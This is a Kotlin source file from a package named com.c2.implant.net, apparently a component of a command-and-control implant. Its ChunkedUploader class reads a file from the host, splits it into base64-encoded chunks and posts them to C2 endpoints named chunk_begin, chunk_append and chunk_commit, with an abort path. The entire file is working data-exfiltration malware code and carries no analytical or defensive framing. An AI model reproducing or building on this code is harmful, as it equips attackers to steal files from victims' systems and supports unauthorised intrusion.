package com.c2.implant.net

import com.c2.implant.core.*
import kotlinx.serialization.json.*
import java.io.File

class ChunkedUploader(
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    private val http: HttpClient,
) {
    private val json = Json { ignoreUnknownKeys = true }
    val chunkSize = 1024 * 1024

    fun upload(file: File, dataType: String,
               compressed: Boolean = false): Boolean {
        val total = file.length().toInt()
        val begin = buildJsonObject {
            put("type", dataType)
            put("total_size", total)
            put("compressed", compressed)
        }.toString().toByteArray()

        val beginResp = http.post("chunk_begin", begin)
        if (!beginResp.isSuccessful) return false
        val sessionId = json.parseToJsonElement(beginResp.body!!.string())
            .jsonObject["session_id"]!!.jsonPrimitive.content

        var seq = 0
        file.inputStream().use { input ->
            val buf = ByteArray(chunkSize)
            while (true) {
                val n = input.read(buf)
                if (n <= 0) break
                val chunk = buf.copyOf(n)
                val payload = buildJsonObject {
                    put("session_id", sessionId)
                    put("seq", seq)
                    put("chunk", CryptoLayer.b64(chunk))
                }.toString().toByteArray()
                val r = http.post("chunk_append", payload)
                if (!r.isSuccessful) {
                    abort(sessionId); return false
                }
                r.close()
                seq++
            }
        }
        val commit = buildJsonObject { put("session_id", sessionId) }
            .toString().toByteArray()
        val commitResp = http.post("chunk_commit", commit)
        val ok = commitResp.isSuccessful
        commitResp.close()
        return ok
    }

    private fun abort(sessionId: String) {
        try {
            val payload = buildJsonObject { put("session_id", sessionId) }
                .toString().toByteArray()
            http.post("chunk_abort", payload).close()
        } catch (_: Exception) {}
    }
}
